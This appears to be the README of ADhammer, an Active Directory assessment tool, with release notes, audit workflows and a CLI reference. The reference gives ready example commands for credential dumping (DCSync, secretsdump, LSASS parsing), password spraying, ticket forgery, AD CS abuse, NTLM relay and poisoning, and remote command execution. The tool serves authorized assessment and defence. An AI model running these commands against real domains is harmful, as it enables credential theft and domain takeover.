<p align="center">
  <img src="https://raw.githubusercontent.com/icedracon/adhammer/main/docs/logo.svg" alt="ADhammer" width="200" />
</p>

<h1 align="center">ADhammer</h1>

<p align="center">
  <strong>Evidence-first Active Directory assessment in Rust.</strong><br />
  Discover the domain. Map Tier-0 paths. Validate only what can be backed by proof.
</p>

<p align="center">
  <a href="https://adhammer.dev/"><strong>WEBSITE</strong></a>
  &nbsp;·&nbsp;
  <a href="#quick-start"><strong>QUICK START</strong></a>
  &nbsp;·&nbsp;
  <a href="https://adhammer.dev/knowledge/"><strong>AUDIT GUIDES</strong></a>
  &nbsp;·&nbsp;
  <a href="#cli-methods-79"><strong>CLI METHODS</strong></a>
  &nbsp;·&nbsp;
  <a href="#10-starting-workflows"><strong>10 STARTING WORKFLOWS</strong></a>
  &nbsp;·&nbsp;
  <a href="https://github.com/icedracon/adhammer/blob/main/docs/VALIDATION.md"><strong>VALIDATION LEDGER</strong></a>
  &nbsp;·&nbsp;
  <a href="https://github.com/icedracon/adhammer/blob/main/CHANGELOG.md"><strong>RELEASE NOTES</strong></a>
</p>

<p align="center">
  <a href="https://github.com/icedracon/adhammer/actions/workflows/ci.yml"><img src="https://img.shields.io/github/actions/workflow/status/icedracon/adhammer/ci.yml?branch=main&style=flat-square&label=CI&color=2EA8FF&labelColor=03060C" alt="CI" /></a>
  <a href="https://github.com/icedracon/adhammer/releases"><img src="https://img.shields.io/github/v/release/icedracon/adhammer?sort=semver&style=flat-square&color=A78BFA&labelColor=03060C" alt="Latest release" /></a>
  <a href="https://crates.io/crates/adhammer"><img src="https://img.shields.io/crates/v/adhammer.svg?style=flat-square&color=55D6BE&labelColor=03060C" alt="crates.io" /></a>
  <a href="https://github.com/icedracon/adhammer/blob/main/LICENSE"><img src="https://img.shields.io/badge/license-MIT-F7C948?style=flat-square&labelColor=03060C" alt="MIT License" /></a>
</p>

<p align="center">
  <strong>Source v1.8.0</strong> &nbsp;·&nbsp; <a href="https://adhammer.dev/guide.html#release-180">Evidence status in every report · DCSync rights on the domain</a>
  &nbsp;·&nbsp; <a href="https://adhammer.dev/guide.html#checks">61 audit rules</a>
  &nbsp;·&nbsp; <a href="https://adhammer.dev/sample/rescan.html">Sample report</a>
</p>

<p align="center">
  <a href="#quick-start"><img src="https://raw.githubusercontent.com/icedracon/adhammer/main/demos/site/assets/scan.gif" alt="ADhammer sample audit results and access paths" width="820" /></a>
</p>

<br />

## From signal to evidence

ADhammer is an open-source CLI for authorized Active Directory security
assessments. It collects directory state, resolves control paths that end at
Tier-0, and gives every finding an evidence status — so a defender knows
what was **observed**, what was **validated with proof**, and what is
**validation owed**. Every report format shows this status since v1.8.0;
before that only the JSON report did.

```
   Discover  ──▶  Map  ──▶  Validate  ──▶  Report
   directory      Tier-0    supported       JSON · HTML · MD
   state          paths     paths only      · BloodHound CE
```

| Signal | Meaning |
|:--|:--|
| **Observed** | A condition was collected from the assessment scope. |
| **Validated** | The report includes the recorded exchange that shows it. |
| **Validation owed** | A lead without evidence so far. Confirm it before you rely on it. |

The [validation ledger](https://github.com/icedracon/adhammer/blob/main/docs/VALIDATION.md) is authoritative for support and
readiness claims.

<br />

## Quick start

```sh
cargo install --locked adhammer
adhammer --help
```

Cargo installs the latest compatible version on [crates.io](https://crates.io/crates/adhammer).
For prebuilt binaries, check the version and platform on the
[GitHub release](https://github.com/icedracon/adhammer/releases/latest).
Use `adhammer --version` to confirm which build produced a report.

<details>
<summary><strong>Start an authorized assessment</strong></summary>
<br />

```sh
# Inspect the surface before any live command.
adhammer --help

# Passive audit workflow.
adhammer scan --help

# Preflight against a real target (no attack surface).
adhammer doctor --domain corp.local --dc dc.corp.local
```

Read the [security policy](https://github.com/icedracon/adhammer/blob/main/SECURITY.md), [validation ledger](https://github.com/icedracon/adhammer/blob/main/docs/VALIDATION.md), and
[release notes](https://github.com/icedracon/adhammer/blob/main/CHANGELOG.md) before an engagement.

</details>

<br />

## What's new in v1.8.0

**The HTML report is new, and every report says how well each finding is
proven.** It opens with the link that the most listed paths use and shows what
cutting it would break. The fixes below it are a list to search, tick off and
print, and every check is an open or closed gate. It is still one file that
loads nothing from the network.

- **Evidence status everywhere.** Until now only the JSON report carried it.
  HTML, Markdown, text, Excel and NDJSON show the same one.
- **DCSync rights on the domain itself.** `P-DcsyncPath` now reports accounts
  that hold full control, permission or ownership rights, or
  `Replicating Directory Changes All` on the domain object. Earlier versions
  missed them. Expect new findings on domains with a directory-sync account or
  Exchange. Such rights can be intended there, so review them first.
- **Fix steps in a safe order.** Findings and check notes share one reviewed
  text that says what to check before you change anything.
- **Excel and NDJSON.** The status is a new last column in the Findings sheet
  and a new field in NDJSON. Everything that was there keeps its place.

[Changelog](https://github.com/icedracon/adhammer/blob/main/CHANGELOG.md) · [Validation ledger](https://github.com/icedracon/adhammer/blob/main/docs/VALIDATION.md)

## What's new in v1.7.2

**The documented command list now matches what the tool ships — exactly.** The
method reference had drifted: three verbs that shipped in earlier builds
(`enum esc8-epa`, `attack pre2k`, `creds pwquality`) were missing from the list,
and the headline counts were off by one.

- **Counts you can trust.** The CLI-method counts are now generated from the
  tool's own command tree, so the reference can never silently fall out of step
  with the verbs the binary actually carries.
- **Control-path analysis in one pass.** The Tier-0 reachability engine now
  solves the whole directory in a single sweep and reports how many principals
  can reach Tier-0 — a clearer at-risk figure than one route per principal per
  domain controller.

[Changelog](https://github.com/icedracon/adhammer/blob/main/CHANGELOG.md) · [Validation ledger](https://github.com/icedracon/adhammer/blob/main/docs/VALIDATION.md)

## What's new in v1.7.1

**A certificate authority count of zero deserves a second look.** Earlier builds
could miss a supplied password during Active Directory Certificate Services
(AD CS) inventory. An anonymous directory connection could then return no
enterprise certificate authorities (CAs) even when the forest had them.

- **Inventory accuracy.** The AD CS inventory now resolves the supplied password
  before connecting. The directory collector warns when a username is present
  and the resolved password is empty.
- **Review earlier reports.** If the count conflicts with the certificate
  administrator’s inventory, confirm the account used for the read and compare
  the result again on v1.7.1. A warning alone does not establish coverage.
- **Test data.** Two test fixtures now use synthetic identifiers.

[How to interpret an empty inventory](https://adhammer.dev/knowledge/ad-cs-certificate-templates.html#inventory)
· [Changelog](https://github.com/icedracon/adhammer/blob/main/CHANGELOG.md) · [Validation ledger](https://github.com/icedracon/adhammer/blob/main/docs/VALIDATION.md)

## Audit coverage added in v1.7.0

The [default audit registry](https://github.com/icedracon/adhammer/blob/main/crates/checks/src/lib.rs) contains **61 rules**.
One rule can produce several finding IDs. The [eight field guides](https://adhammer.dev/knowledge/)
link the rules to worked examples from v1.6.1. Those reports predate the three
registry additions below.

| Review area | What to confirm with the owner |
|:--|:--|
| [Certificate authorities](https://adhammer.dev/guide.html#check-A-AdcsCa) | Certificate renewal dates, signatures and the approved trust inventory. |
| [On-premises Exchange](https://adhammer.dev/guide.html#check-P-Exchange) | Ownership of privileged groups and directory permissions. |
| [Configuration Manager](https://adhammer.dev/guide.html#check-P-Sccm) | Ownership of site servers and directory publishing rights. |

These checks describe observed configuration. Live validation of the three
rules is not yet established in the [validation ledger](https://github.com/icedracon/adhammer/blob/main/docs/VALIDATION.md).

## What's new in v1.6.3

- **Age checks read the real clock.** Nine time-based checks (krbtgt age,
  inactive accounts, stale computers, LAPS expiry and more) had been measuring
  from a date fixed in the source, so they under-reported by months. They now
  measure from the scan time — re-run a scan to catch what earlier runs missed.
- Internal cleanup of synthetic test fixtures; no behaviour change beyond the
  age fix.

## What ships in v1.6.1

Survives Active Directory domain controllers that **enforce LDAP channel
binding** (`LdapEnforceChannelBinding=2`).

- **Channel-binding fallback** — a simple bind that the DC rejects with
  `LDAP_STRONG_AUTH_REQUIRED` (result 8) is retried automatically as an NTLM
  SASL bind carrying the TLS channel-binding token. No configuration needed.
- **Pick the bind yourself** — `adhammer scan --auth-method
  <simple|ntlm|kerberos|auto>`; `ntlm` skips the simple-bind probe on DCs
  that log every rejected bind.
- **More report formats** — `--format xlsx` (Summary / Findings /
  AttackPaths workbook) and `--format ndjson` (one JSON finding per line).
- **Ticket persistence** — `attack rbcd` and `attack constrained` write a
  ccache usable with `KRB5CCNAME`.
- **Purple mode MVP** — `attack roast|dcsync|esc1 --purple` prints the
  Windows Event IDs, the ATT&CK technique and the matching rule in
  [`detections/`](https://github.com/icedracon/adhammer/tree/main/detections/) after a successful run.

v1.6.0 added Windows Server 2025 / KB5014754 support for `attack esc1`,
pass-the-hash DCSync, `doctor --client` workstation preflight, and a
hard-audited error classifier.

Full detail: [CHANGELOG.md](https://github.com/icedracon/adhammer/blob/main/CHANGELOG.md).

| Surface | What it gives you |
|:--|:--|
| **Directory assessment** | LDAP collection, AD CS context, delegation, trust, hygiene, and posture analysis. |
| **Attack-path graph** | Directional control edges and the cheapest viable routes to Tier-0. |
| **Evidence outputs** | JSON, HTML, Markdown, and BloodHound CE export — findings, paths, and proof kept connected. |
| **First-touch discovery** | Scoped DNS, AD web-surface, and anonymous posture workflows. |
| **Rust ecosystem** | Published icedracon protocol crates that can be consumed independently. |

<br />

## Scope boundaries

<p align="center">
  <img src="https://img.shields.io/badge/AD%20PENTEST-NATIVE%20SCOPE-2EA8FF?style=flat-square&labelColor=03060C" alt="AD pentest: native scope" />
  <img src="https://img.shields.io/badge/SIEM-JSON%20HANDOFF-A78BFA?style=flat-square&labelColor=03060C" alt="SIEM: JSON handoff" />
  <img src="https://img.shields.io/badge/EDR%20%2F%20DLP-EXTERNAL%20CONTROLS-F7C948?style=flat-square&labelColor=03060C" alt="EDR and DLP: external controls" />
  <img src="https://img.shields.io/badge/WEB%20%2F%20APK-SEPARATE%20SCOPE-55D6BE?style=flat-square&labelColor=03060C" alt="Web and APK: separate scope" />
</p>

| Domain | ADhammer's role |
|:--|:--|
| **SIEM / case workflow** | Machine-readable JSON evidence for downstream CI, SIEM, and scoring pipelines — not a built-in vendor connector. |
| **EDR / DLP** | External controls. Authorized assessments create observable protocol activity; ADhammer ships no evasion or endpoint-agent capability. |
| **Sigma / YARA** | Three Sigma rules ship in [`detections/`](https://github.com/icedracon/adhammer/tree/main/detections/) for the purple-mode verbs; no YARA. Broader detection content belongs in the team's approved detection-engineering workflow. |
| **Web / APK pentest** | Separate disciplines. ADhammer's web capability targets AD-facing surfaces only. |

<p align="center">
  <code>ADhammer assessment</code> &nbsp;→&nbsp; <code>evidence-rich JSON report</code> &nbsp;→&nbsp; <code>your approved detection / case workflow</code>
</p>

<br />

## Built for

- **Assessors** — scoped AD reconnaissance, analysis, and supported validation.
- **Defenders** — findings that distinguish observed conditions, recorded proof, and validation still owed.
- **Rust developers** — reusable protocol crates and an SDK for integration.

<br />

## The icedracon stack

ADhammer is the application layer on top of published, standalone Rust crates
for Microsoft security protocols. Use the binary for an assessment, or adopt a
single crate when you need a lower-level building block. Publication alone
does not establish production readiness — each crate has its own maturity and
validation status.

| Layer | Crates |
|:--|:--|
| **Transport** | [`dcerpc`](https://crates.io/crates/dcerpc) · [`smb2-client`](https://crates.io/crates/smb2-client) · [`ms-ndr`](https://crates.io/crates/ms-ndr) |
| **Directory / graph** | [`adhammer-collector`](https://crates.io/crates/adhammer-collector) · [`adhammer-graph`](https://crates.io/crates/adhammer-graph) · [`bloodhound-export`](https://crates.io/crates/bloodhound-export) |
| **Auth / crypto** | [`ntlmssp`](https://crates.io/crates/ntlmssp) · [`ms-pac-forge`](https://crates.io/crates/ms-pac-forge) · [`dpapi-ng`](https://crates.io/crates/dpapi-ng) |
| **AD CS / RPC** | [`ms-icpr`](https://crates.io/crates/ms-icpr) · [`ms-crtd`](https://crates.io/crates/ms-crtd) · [`ms-drsr`](https://crates.io/crates/ms-drsr) |

Wider ecosystem: [icedracon's repositories](https://github.com/icedracon?tab=repositories) · [SDK docs](https://docs.rs/adhammer-sdk).

<br />

## 10 starting workflows

These examples cover authorized discovery and configuration review. They
were checked against v1.6.0 source and provide no new live-validation evidence.
The [CLI reference](#cli-methods) follows the examples.

Replace `example.test` hosts and account names only within your approved scope.
Use a trusted LDAPS certificate, protect `audit-password.txt`, and keep collected
output private. These commands make network connections; read-only does not
mean invisible or impact-free. Missing reads and empty findings are not an
all-clear. See the [validation ledger](https://github.com/icedracon/adhammer/blob/main/docs/VALIDATION.md) for support limits.

<details>
<summary><strong>Open the ten examples and their interpretation</strong></summary>

### 1. Check DC reachability

```sh
adhammer doctor --domain example.test --dc dc.example.test --timeout 3 --json
```

DNS SRV discovery and TCP probes, without credentials. Read `checks`, `ran`,
`failed`, and `verdict`; a skipped bind does not establish authentication.

### 2. Check a workstation's reachable services

```sh
adhammer doctor --client workstation.example.test --timeout 3 --json
```

Probes SMB, WinRM, and RDP ports. Reachability is not authenticated posture,
service security, or permission to execute anything on the host.

### 3. Read anonymous directory metadata

```sh
adhammer enum ldap-info --url ldaps://dc.example.test:636 --text
```

Reads RootDSE metadata exposed to an anonymous connection. It does not enumerate
all directory objects or prove a vulnerability. Anonymous access may be restricted.

### 4. Inventory AD-integrated DNS

```sh
adhammer enum dns --url ldaps://dc.example.test:636 --user auditor@example.test --password "@file:./audit-password.txt" --text
```

Reviews visible zones and records. Visibility is permission-dependent; a record
does not establish that its host is reachable.

### 5. Review certificate-template configuration

```sh
adhammer check adcs --url ldaps://dc.example.test:636 --user auditor@example.test --password "@file:./audit-password.txt" --json
```

Returns a JSON findings array from template rules. Review affected objects,
detail, and remediation. This does not issue certificates or perform a complete
ACL or CA-registry audit.

### 6. Read CA registry settings

```sh
adhammer enum esc --host ca.example.test --domain EXAMPLE --user auditor --password "@file:./audit-password.txt" --ca EXAMPLE-CA --text
```

Requires approved SMB/MS-RRP access and readable CA configuration. Correlate
findings with the host role; missing registry reads are not secure defaults.
Do not enable Remote Registry merely to run this example.

### 7. Discover CAs and inspect HTTP enrollment exposure

```sh
adhammer enum adcs --url ldaps://dc.example.test:636 --user auditor@example.test --password "@file:./audit-password.txt" --text
```

Authorization must cover both LDAP discovery **and HTTP/80 probes to discovered
CA hosts**. This is not passive enumeration or a complete HTTPS/EPA audit.
Exposure is not proof of a working relay path.

### 8. Review DC configuration posture

```sh
adhammer enum posture --host dc.example.test --domain EXAMPLE --user auditor --password "@file:./audit-password.txt" --text
```

Reads available LDAP-signing/channel-binding registry settings and probes named
pipes. Requires appropriate SMB/MS-RRP permissions; no coercion or relay is
executed by this example. Confirm missing values administratively.

### 9. Discover directory-published SCCM infrastructure

```sh
adhammer enum sccm --url ldaps://dc.example.test:636 --user auditor@example.test --password "@file:./audit-password.txt" --text
```

Reviews the SCCM/MECM footprint visible in LDAP. Published objects are inventory
leads, not proof of current service availability or exploitable configuration.

### 10. Discover directory-published SCOM infrastructure

```sh
adhammer enum scom --url ldaps://dc.example.test:636 --user auditor@example.test --password "@file:./audit-password.txt" --text
```

Reviews directory-published management infrastructure. Incomplete permissions
or stale objects can affect the result; validate the inventory with its owners.

</details>

<a id="cli-methods-79"></a>

## CLI methods (79)

These examples do not grant permission to assess a target. Names ending in
`.local` can resolve in real environments. Do not paste these commands unchanged.
Review scope, impact, and the validation ledger first. The `--insecure` flag
disables certificate verification. Keep verification enabled in production.
Full help on any verb:
`adhammer <group> <verb> --help`.

### Top-level and setup

| Verb | What it does | Example |
|:--|:--|:--|
| `scan` | LDAP collection → control-path graph → checks → scored report | `adhammer scan --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure --out report.json` |
| `auto` | Guided: scan → validate + PoC → multi-format bundle | `adhammer auto --url ldaps://dc.corp.local:636 --user Administrator --password env:ADHAMMER_PASSWORD --insecure` |
| `run` | No-cred black-box: DNS SRV → DC/KDC/GC discovery | `adhammer run --domain corp.local --host 192.0.2.10` |
| `doctor` | Preflight (SRV / TCP / classified bind) with a named fix per failure | `adhammer doctor --domain corp.local --dc dc.corp.local --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure` |
| `gaps` | List every deferred item + its external-tool fallback | `adhammer gaps` |
| `completions` | Generate shell completions to stdout | `adhammer completions bash \| sudo tee /etc/bash_completion.d/adhammer` |
| `man` | Render man page (roff) to stdout | `adhammer man \| sudo tee /usr/share/man/man1/adhammer.1` |
| `setup krb5` | Write a working krb5.conf | `adhammer setup krb5 --realm CORP.LOCAL --dc dc.corp.local --out ~/.krb5.conf` |

### enum (23) — read-only enumeration

| Verb | What it does | Example |
|:--|:--|:--|
| `enum samr` | SAM user enumeration over MS-SAMR | `adhammer enum samr --host dc.corp.local --domain corp.local --user Administrator --password @file:./pw` |
| `enum lsa` | LSA secret query (LsarRetrievePrivateData) | `adhammer enum lsa --host dc.corp.local --domain corp.local --user Administrator --password @file:./pw --name DPAPI_SYSTEM` |
| `enum net` | Network sweep of AD-relevant ports | `adhammer enum net --targets 192.0.2.0/24` |
| `enum dns` | LDAP-integrated DNS zones dump | `adhammer enum dns --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure` |
| `enum adcs` | AD CS templates + CAs inventory | `adhammer enum adcs --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure` |
| `enum esc` | Read CA registry settings | `adhammer enum esc --help` |
| `enum esc8-epa` | ESC8 web-enrollment channel-binding (EPA) probe — opt-in, active | `adhammer enum esc8-epa --host ca.corp.local` |
| `enum posture` | DC posture: SMB signing / channel binding / LDAP integrity | `adhammer enum posture --host dc.corp.local --domain corp.local --user Administrator --password @file:./pw` |
| `enum sessions` | Logon sessions over NetSessionEnum | `adhammer enum sessions --host dc.corp.local --domain corp.local --user Administrator --password @file:./pw` |
| `enum wkssvc` | WKSSVC transports + WKS info | `adhammer enum wkssvc --host dc.corp.local --domain corp.local --user Administrator --password @file:./pw` |
| `enum hku` | HKEY_USERS SID inventory via WINREG | `adhammer enum hku --host dc.corp.local --domain corp.local --user Administrator --password @file:./pw` |
| `enum sccm` | SCCM/MECM management-point inventory | `adhammer enum sccm --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure` |
| `enum scom` | SCOM management-server inventory | `adhammer enum scom --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure` |
| `enum krb-users` | Kerberos user enum (no LDAP creds) | `adhammer enum krb-users --realm CORP.LOCAL --kdc dc.corp.local --userlist users.txt` |
| `enum web` | AD-adjacent HTTP surface fingerprint | `adhammer enum web --host dc.corp.local --fast` |
| `enum nullbind` | Anonymous SMB null-session probe | `adhammer enum nullbind --host dc.corp.local` |
| `enum rpc-null` | Null-session RPC endpoint enumeration | `adhammer enum rpc-null --host dc.corp.local` |
| `enum shares` | Anonymous share enumeration | `adhammer enum shares --host dc.corp.local --anon` |
| `enum host` | Anonymous host fingerprint | `adhammer enum host --host dc.corp.local --anon` |
| `enum sysvol` | SYSVOL GPP cpassword walker | `adhammer enum sysvol --host dc.corp.local --anon` |
| `enum ldap-info` | Anonymous RootDSE fingerprint | `adhammer enum ldap-info --url ldap://dc.corp.local` |
| `enum ldap-users` | Anonymous LDAP user listing | `adhammer enum ldap-users --url ldap://dc.corp.local --anon` |
| `enum anon-services` | rsync / FTP / TFTP anonymous probes | `adhammer enum anon-services --host 192.0.2.10` |

### attack (37) — active, grouped by intent

<details open>
<summary><strong>Kerberos & credentials (10)</strong> — roast, spray, TGT, DCSync, dumps, hash unmasks</summary>

| Verb | What it does | Example |
|:--|:--|:--|
| `attack roast` | AS-REP roast + Kerberoast (hashcat output) | `adhammer attack roast --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure --kdc dc.corp.local` |
| `attack spray` | Kerberos password spray + user enum | `adhammer attack spray --kdc dc.corp.local --realm CORP.LOCAL --userlist users.txt --password 'Winter2026!'` |
| `attack asktgt` | Ask-TGT → reusable ccache | `adhammer attack asktgt --user Administrator --realm CORP.LOCAL --kdc dc.corp.local --password @file:./pw --out admin.ccache` |
| `attack pre2k` | Pre-Windows-2000 computer default-password check (AS-REQ → TGT) | `adhammer attack pre2k --realm CORP.LOCAL --kdc dc.corp.local --computers computers.txt` |
| `attack dcsync` | DRSUAPI replication → creds (password OR **`--nt-hash`**) | `adhammer attack dcsync --host dc.corp.local --domain corp.local --user Administrator --nt-hash @file:./admin.nt --target krbtgt` |
| `attack secretsdump` | Full SAM/LSA/NTDS dump | `adhammer attack secretsdump --host dc.corp.local --domain corp.local --user Administrator --password @file:./pw` |
| `attack gmsa` | gMSA managed-password extraction | `adhammer attack gmsa --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure --target gmsa_svc` |
| `attack laps` | LAPS password read | `adhammer attack laps --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure` |
| `attack unpac` | PKINIT → PAC_CREDENTIAL_INFO → NT hash | `adhammer attack unpac --kdc dc.corp.local --realm CORP.LOCAL --user Administrator --key esc1.pfx.key.pem --cert esc1.pfx` |
| `attack dpapi-master-key` | Offline DPAPI masterkey decrypt | `adhammer attack dpapi-master-key --file ./mk.dat --sid S-1-5-21-1-2-3-500 --password @file:./userpw` |

</details>

<details>
<summary><strong>Delegation & S4U (4)</strong></summary>

| Verb | What it does | Example |
|:--|:--|:--|
| `attack rbcd` | S4U2Self + S4U2Proxy via RBCD | `adhammer attack rbcd --kdc dc.corp.local --realm CORP.LOCAL --account 'attacker$' --account-password @file:./attacker.pw --impersonate Administrator --target-spn cifs/target.corp.local` |
| `attack constrained` | S4U chain via `msDS-AllowedToDelegateTo` | `adhammer attack constrained --kdc dc.corp.local --realm CORP.LOCAL --account svc_deleg --account-password @file:./svc.pw --impersonate Administrator --target-spn cifs/target.corp.local` |
| `attack unconstrained` | Unconstrained delegation abuse | `adhammer attack unconstrained --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure` |
| `attack shadowcred` | Shadow Credentials via `msDS-KeyCredentialLink` | `adhammer attack shadowcred --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure --target 'DC01$' --pkinit --kdc dc.corp.local --realm CORP.LOCAL` |

</details>

<details>
<summary><strong>Ticket forgery (4)</strong></summary>

| Verb | What it does | Example |
|:--|:--|:--|
| `attack golden` | Forge golden TGT + optional KDC-accept verify | `adhammer attack golden --kdc dc.corp.local --realm CORP.LOCAL --krbtgt-aes256 @file:./krbtgt.key --domain-sid S-1-5-21-1-2-3 --user Administrator --rid 500 --out golden.ccache --verify-spn ldap/dc.corp.local` |
| `attack silver` | Forge silver ticket (per-SPN) | `adhammer attack silver --realm CORP.LOCAL --service-aes256 @file:./svc.key --spn cifs/target.corp.local --domain-sid S-1-5-21-1-2-3 --user Administrator --rid 500 --out silver.ccache` |
| `attack diamond` | Diamond ticket (forged PAC in real TGT) | `adhammer attack diamond --kdc dc.corp.local --realm CORP.LOCAL --template-user Administrator --template-password @file:./pw --krbtgt-aes256 @file:./krbtgt.key --domain-sid S-1-5-21-1-2-3 --out diamond.ccache` |
| `attack ptt` | Pass-the-ticket (golden → TGS → AP-REQ → exec) | `adhammer attack ptt --host target.corp.local --spn cifs/target.corp.local --kdc dc.corp.local --realm CORP.LOCAL --domain-sid S-1-5-21-1-2-3 --krbtgt-aes256 @file:./krbtgt.key --user Administrator --rid 500 --command whoami` |

</details>

<details>
<summary><strong>AD CS (5)</strong></summary>

| Verb | What it does | Example |
|:--|:--|:--|
| `attack esc1` | AD CS ESC1 chain + optional PKINIT (**auto-`--sid`**) | `adhammer attack esc1 --host dc.corp.local --domain corp.local --user Administrator --password @file:./pw --ca CORP-CA --template VulnUser --upn 'Administrator@corp.local' --pkinit --kdc dc.corp.local` |
| `attack icpr-esc1` | Direct ICPR path (ESC1/3/6/15) with **`--sid`** support | `adhammer attack icpr-esc1 --host dc.corp.local --domain corp.local --user Administrator --password @file:./pw --ca CORP-CA --template VulnUser --target-upn 'Administrator@corp.local' --sid S-1-5-21-1-2-3-500 --out esc1.pfx` |
| `attack esc4` | ESC4 template-DACL modify → ESC1 chain | `adhammer attack esc4 --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure --template VulnTemplate --commit` |
| `attack esc17` | ESC17 enrollee-supplies-subject server-auth cert (dNSName SAN → TLS impersonation) | `adhammer attack esc17 --host dc.corp.local --domain corp.local --user lowpriv --password @file:./pw --ca CORP-CA --template WebServer --dns wsus.corp.local --out wsus.crt` |
| `attack forge` | ESC12 offline cert forge from a recovered CA cert+key (→ `unpac`/`ptt`) | `adhammer attack forge --ca-cert CORP-CA.crt --ca-key CORP-CA.key.pem --upn 'Administrator@corp.local' --sid S-1-5-21-1-2-3-500 --out admin.crt` |

</details>

<details>
<summary><strong>Coercion & relay (4)</strong></summary>

| Verb | What it does | Example |
|:--|:--|:--|
| `attack coerce` | Coerce DC auth (PetitPotam / EFSR / DFSCoerce / PrinterBug) | `adhammer attack coerce --host dc.corp.local --domain corp.local --user Administrator --password @file:./pw --listener 192.0.2.100` |
| `attack capture` | SMB NetNTLMv2 capture listener (needs root) | `sudo adhammer attack capture --listen 0.0.0.0:445` |
| `attack poison` | LLMNR / NBT-NS poisoner (needs root) | `sudo adhammer attack poison --spoof-ip 192.0.2.100` |
| `attack relay` | NTLM relay to LDAPS / SMB targets | `sudo adhammer attack relay --target-dc dc.corp.local --realm CORP.LOCAL --target-object CN=Administrator` |

</details>

<details>
<summary><strong>Remote exec (4)</strong></summary>

| Verb | What it does | Example |
|:--|:--|:--|
| `attack exec` | SVCCTL remote exec | `adhammer attack exec --host target.corp.local --domain corp.local --user Administrator --password @file:./pw --command whoami` |
| `attack atexec` | AT/TSCH remote exec | `adhammer attack atexec --host target.corp.local --domain corp.local --user Administrator --password @file:./pw --command whoami` |
| `attack wmiexec` | WMI remote exec | `adhammer attack wmiexec --host target.corp.local --domain corp.local --user Administrator --password @file:./pw --command whoami --fast` |
| `attack winrm` | WinRM remote exec (`--shell {cmd,powershell}`) | `adhammer attack winrm --host target.corp.local --domain corp.local --user Administrator --password @file:./pw --command whoami --shell powershell` |

</details>

<details>
<summary><strong>LDAP write / Server 2025 (3)</strong></summary>

| Verb | What it does | Example |
|:--|:--|:--|
| `attack abuse` | LDAP abuse: add-spn / add-member / set-password / write-rbcd / … | `adhammer attack abuse --action add-spn --target victim --value FAKE/x.corp.local --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure --commit` |
| `attack dns` | ADIDNS record add / modify / tombstone / delete | `adhammer attack dns --action add-a --name webhook --ip 192.0.2.55 --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure` |
| `attack badsuccessor` | Server 2025 dMSA takeover | `adhammer attack badsuccessor --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure --dmsa-name 'takeover$' --target targetuser --commit` |

</details>

<details>
<summary><strong>Detection-only + misc (3)</strong></summary>

| Verb | What it does | Example |
|:--|:--|:--|
| `attack zerologon` | SAFE Zerologon detection (CVE-2020-1472) — never resets | `adhammer attack zerologon --host dc.corp.local --netbios DC01` |
| `attack dcshadow` | DCShadow replication injection | `adhammer attack dcshadow --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure` |
| `attack mssql` | MSSQL query (feature-gated) | `adhammer attack mssql --host target.corp.local --domain corp.local --user Administrator --password @file:./pw --query 'SELECT @@version'` |

</details>

### kerb · creds · check · ldap · lsa

| Verb | What it does | Example |
|:--|:--|:--|
| `kerb pkinit` | Pass-the-cert → TGT ccache | `adhammer kerb pkinit --user Administrator --realm CORP.LOCAL --kdc dc.corp.local --key admin.key.pem --cert admin.crt --out admin.ccache` |
| `kerb u2u-nt` | U2U + PAC → NT hash | `adhammer kerb u2u-nt --kdc dc.corp.local --realm CORP.LOCAL --user Administrator --key admin.key.pem --cert admin.crt` |
| `kerb trust-mint` | Mint cross-realm TGT from a trust key | `adhammer kerb trust-mint --user 'PARTNER$' --realm CORP.LOCAL --kdc dc.corp.local --password @file:./trust.key --out cross.ccache` |
| `kerb trust-dump` | Enumerate cross-forest trusts | `adhammer kerb trust-dump --url ldaps://dc.corp.local:636 --user Administrator --password @file:./pw --insecure` |
| `creds gpp-decrypt` | MS14-025 cpassword → plaintext | `adhammer creds gpp-decrypt 'edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh...'` |
| `creds kdbx-extract` | KDBX4 decrypt with known master password | `adhammer creds kdbx-extract --file vault.kdbx --password @file:./master.pw` |
| `creds pwquality` | Offline password-quality audit over an admin-supplied hash dump | `adhammer creds pwquality --dump ./secretsdump.txt` |
| `check adcs` | Review certificate template configuration | `adhammer check adcs --help` |
| `check wdigest` | UseLogonCredential registry check | `adhammer check wdigest --host target.corp.local --domain corp.local --user Administrator --password @file:./pw` |
| `ldap auth` | Cert-based LDAPS bind (SASL EXTERNAL) | `adhammer ldap auth --host dc.corp.local --port 636 --pfx admin.pfx --pfx-password @file:./pfxpw` |
| `lsa lsass-parse` | Offline minidump reader | `adhammer lsa lsass-parse ./lsass.dmp` |

### Global flags (compose with any verb)

| Flag | Effect |
|:--|:--|
| `--fast` (or `ADHAMMER_FAST=1`) | Strip deliberate pacing (WMI backoff, network-sweep timeouts). Safety controls unaffected. |
| `-q` / `--quiet` | Suppress decorative stderr chrome; data on stdout untouched. |
| `--no-color` | Drop ANSI color (equivalent to `NO_COLOR=1`). |
| `--json` / `--text` | Force JSON envelope / human output for attack/enum/dump. |
| `-v` / `-vv` / `-vvv` | Verbosity: info → debug → trace. |
| `--socks <host:port>` | Route ALL outbound TCP through a SOCKS5 pivot. |

### Secret conventions (every credential flag)

| Form | Example |
|:--|:--|
| File | `--password @file:/path/to/pw` |
| Env var | `--password env:ADHAMMER_PASSWORD` |
| Secure prompt | `--password ''` with the env var unset |

Literal secrets on argv are **rejected** by the SecretString guard to prevent
shell-history leakage. Same convention applies to `--nt-hash`,
`--krbtgt-aes256`, `--service-aes256`, `--pfx-password`.

<br />

## Reference shelf

| Need | Go here |
|:--|:--|
